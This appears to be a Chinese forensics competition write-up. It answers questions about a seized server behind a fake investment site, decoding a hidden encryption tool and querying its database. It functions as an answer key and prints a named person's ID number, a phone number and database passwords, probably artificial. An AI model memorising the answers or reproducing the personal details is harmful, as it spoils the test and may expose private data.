![image.png](./images/131.webp)

12.对集群内的服务器进行分析，提取该服务器SSH服务监听的TCP端口号？[答案格式：123]

![PixPin_2026-08-16_19-21-44.png](./images/132.webp)

`22`端口

13.对集群内的服务器进行分析，提取该服务器网卡的IP地址？[答案格式：127.0.0.1]

![image.png](./images/133.webp)

`192.168.0.70`

14.对集群内的服务器进行分析，提取金麟资本理财网站对应的域名？[答案格式：baidu.com]

![image.png](./images/134.webp)

`jlzb.vip`
15.对集群内的服务器进行分析，服务器中有个加密工具，请给出该工具的名字？[答案格式：abc_def.sh]
一般这种都是找家目录

![image.png](./images/135.webp)

果然有一个自解压脚本

![PixPin_2026-08-16_19-38-01.png](./images/136.webp)

在44行以后就是加密文件，44行以前是文件处理sh

![PixPin_2026-08-16_19-38-40.png](./images/137.webp)

写一个解密脚本

```
import gzip
with open(r'.\encrypt_tool.py', 'rb') as f:
    lines = f.readlines()
data = b''.join(lines[43:])
result = gzip.decompress(data)
print(result.decode('utf-8'))
```

得到

```
#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
加密工具 - 用于服务器取证
适用于数据库备份

加密层次：
  第1层: XOR加密 (密钥: 0x5A, 位置偏移 i%256)
  第2层: Base64编码
  第3层: 字符替换表 (ABCD...+/ -> ZYXW...+/)
  第4层: 十六进制转换

用法:
  python encrypt_tool.py --input <文件路径> --output <输出路径>
  python encrypt_tool.py <输入路径> <输出路径>
  python encrypt_tool.py --db --output <输出路径>
"""

import os
import sys
import base64
import gzip
import subprocess
import argparse

try:
    import codecs
    def read_file(path):
        with codecs.open(path, 'r', encoding='utf-8') as f:
            return f.read()
    def write_file(path, content):
        with codecs.open(path, 'w', encoding='utf-8') as f:
            f.write(content)
except ImportError:
    # Python 2
    def read_file(path):
        with open(path, 'rb') as f:
            return f.read().decode('utf-8')
    def write_file(path, content):
        with open(path, 'wb') as f:
            f.write(content.encode('utf-8'))

XOR_KEY = 0x5A
BASE64_TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
CUSTOM_TABLE = "ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba9876543210+/"

def xor_encrypt(data):
    """第1层: XOR加密"""
    result = []
    for i, c in enumerate(data):
        result.append(chr(ord(c) ^ (XOR_KEY + i) % 256))
    return ''.join(result)

def char_swap_encode(data):
    """第3层: 字符替换编码"""
    trans = str.maketrans(BASE64_TABLE, CUSTOM_TABLE)
    return data.translate(trans)

def obfuscate(data):
    """4层混淆加密"""
    step1 = xor_encrypt(data)
    step2 = base64.b64encode(step1.encode('utf-8')).decode('ascii')
    step3 = char_swap_encode(step2)
    step4 = step3.encode('utf-8').hex()
    return step4

def encrypt_file(input_path, output_path):
    """加密目标文件"""
    content = read_file(input_path)
    obfuscated = obfuscate(content)
    write_file(output_path, obfuscated)
    print("[OK] %s -> %s" % (input_path, output_path))

def main():
    is_db = '--db' in sys.argv

    # 参数位置判断
    if len(sys.argv) >= 3 and not sys.argv[1].startswith('-'):
        input_path = sys.argv[1]
        output_path = sys.argv[2]
    else:
        parser = argparse.ArgumentParser(description='加密文件加密工具')
        parser.add_argument('--input', '-i', help='输入文件路径')
        parser.add_argument('--output', '-o', help='输出文件路径')
        parser.add_argument('--db', action='store_true', help='数据库备份模式')
        args = parser.parse_args()

        input_path = args.input if not args.db else None
        output_path = args.output
        is_db = args.db

    print("=" * 60)
    print("  数据库文件加密工具")
    print("=" * 60)
    print("")

    if is_db:
        db_user = 'root'
        db_pass = 'pgscup@o26'
        db_name = 'jinqin'
        password = 'JDSJ2026@Backup'

        print("[*] 正在备份数据库...")
        print("    数据库: %s" % db_name)
        print("    输出: %s" % output_path)
        print("")

        try:
            # 步骤1: mysqldump -> 临时gz文件
            temp_sql = '/tmp/backup_temp.sql'
            dump_cmd = 'mysqldump -uroot -p"pgscup@o26" --single-transaction --quick %s > %s' % (db_name, temp_sql)
            print("[*] 执行mysqldump...")
            ret = os.system(dump_cmd)
            if ret != 0:
                print("[ERROR] mysqldump失败, 返回码: %d" % ret)
                sys.exit(1)
            print("[OK] mysqldump完成")

            # 步骤2: gzip压缩
            temp_gz = '/tmp/backup_temp.sql.gz'
            gzip_cmd = 'gzip -9 -c < %s > %s' % (temp_sql, temp_gz)
            print("[*] 执行gzip压缩...")
            ret = os.system(gzip_cmd)
            if ret != 0:
                print("[ERROR] gzip失败, 返回码: %d" % ret)
                os.remove(temp_sql)
                sys.exit(1)
            print("[OK] gzip压缩完成")
            os.remove(temp_sql)

            # 步骤3: openssl加密 (去掉-pbkdf2选项，兼容老版本openssl)
            print("[*] 执行openssl加密...")
            openssl_cmd = 'openssl aes-256-cbc -salt -pass pass:%s -in %s -out %s' % (password, temp_gz, output_path)
            ret = os.system(openssl_cmd)
            if ret != 0:
                print("[ERROR] openssl失败, 返回码: %d" % ret)
                os.remove(temp_gz)
                sys.exit(1)
            print("[OK] openssl加密完成")
            os.remove(temp_gz)

            size = os.path.getsize(output_path)
            print("")
            print("[OK] 完成: %s (%.2f MB)" % (output_path, size/1024/1024))
            print("")
            print("[INFO] 数据库备份密码: %s" % password)

        except Exception as e:
            print("[ERROR] %s" % str(e))
            sys.exit(1)

    else:
        if not input_path or not output_path:
            print("[ERROR] 请指定输入和输出文件路径")
            print("用法: python encrypt_tool.py --input <文件> --output <输出>")
            sys.exit(1)

        if not os.path.exists(input_path):
            print("[ERROR] 文件不存在: %s" % input_path)
            sys.exit(1)

        parent_dir = os.path.dirname(output_path)
        if parent_dir and not os.path.exists(parent_dir):
            os.makedirs(parent_dir)

        encrypt_file(input_path, output_path)
        print("")
        print("[OK] 加密完成")

if __name__ == "__main__":
    main()

进程已结束，退出代码为 0
```

17.对集群内的服务器进行分析，服务器中加密工具第1层加密的XOR密钥是什么？[答案格式：按实际填写]
`0x5a`

18.对集群内的服务器进行分析，给出MySQL数据库root用户的密码？[答案格式：abc@123]
`pgscup@o26`
在上面有

19.对集群内的服务器进行分析，请给出网站后台数据库中存放聊天记录的数据表名字？[答案格式：adb_def]
找到已解密的数据库文件backup decrypted

![image.png](./images/138.webp)

导出，用弘连的数据库工具分析，选择 sql 文件

![](https://www.digiforensics.cn/editor-assets/2026/06/db5929c9f94b995c90f10378c7e8ef487aac274f.png?v=db5929c9f94b)

`user_chat`
20.对集群内的服务器进行分析，分析网站后台用户密码加密算法中type=0时的初始盐值是什么[答案格式：ABC]

![image.png](./images/139.webp)

vscode真是个好东西…
21.对集群内的服务器进行应用取证，提取该Laravel应用的APP_KEY值的后8位？[答案格式：英文数字混合字符串]\
注意到`.obf`后缀，应该和计算机第一部分20题是一道题，还是要解密…
`otS+rWI=`

![image.png](./images/140.webp)

`pgscup@o26`

22.对集群内的服务器进行取证分析，金麟资本理财网站后台有多少个机器人？[答案格式：123]

![image.png](./images/141.webp)

3个

23.对集群内的服务器进行资金流水取证，提取该平台数据库中聊天记录总数？[答案格式：123]

![image.png](./images/142.webp)

11494
24.对集群内的服务器进行数据库取证，提取该平台数据库中注册用户总记录数？[答案格式：123]

![image.png](./images/143.webp)

21722
25.对集群内的服务器进行取证分析，提取平台内用户季丽华的身份证号？[答案格式：18位身份证]

![image.png](./images/144.webp)

370100196901274436

26.对集群内的服务器进行资金流水取证，提取该平台数据库中钱包流水金额第二大的用户名字？[答案格式：张三]

![image.png](./images/145.webp)

```
SELECT ur.name, total_amount
FROM (SELECT w.user_id, SUM(w.change) AS total_amount FROM wallet_log w GROUP BY w.user_id) AS t
JOIN user_real ur ON t.user_id = ur.user_id
ORDER BY ABS(t.total_amount) DESC
LIMIT 2;
```

27.对集群内的服务器进行数据库取证，提取该平台法币交易中交易笔数最多的卖家的交易笔数？[答案格式：123]

![image.png](./images/146.webp)

```
SELECT seller_id, COUNT(*) AS deal_count
FROM legal_deal
GROUP BY seller_id
ORDER BY deal_count DESC
```

28.对集群内的服务器进行资金流水取证，提取该平台已完成结算的杠杆交易中保证金总额最多的用户的保证金总额？[答案格式：100.00]

```
SELECT user_id,SUM(l.caution_money) AS total_caution
FROM lever_transaction l
WHERE l.status = 3
GROUP BY l.user_id
ORDER BY total_caution DESC ;
```

29.对集群内的服务器进行资金流水取证，提取该平台商家中余额最小的商家的手机号？[答案格式：18036310808]

![image.png](./images/147.webp)

数据量小，用眼瞪就行
`15860623709`

30.对集群内的服务器进行资金流水取证，提取该平台商家中余额最小的商家的余额？[答案格式：100.0]
8461.4

![image.png](./images/148.webp)
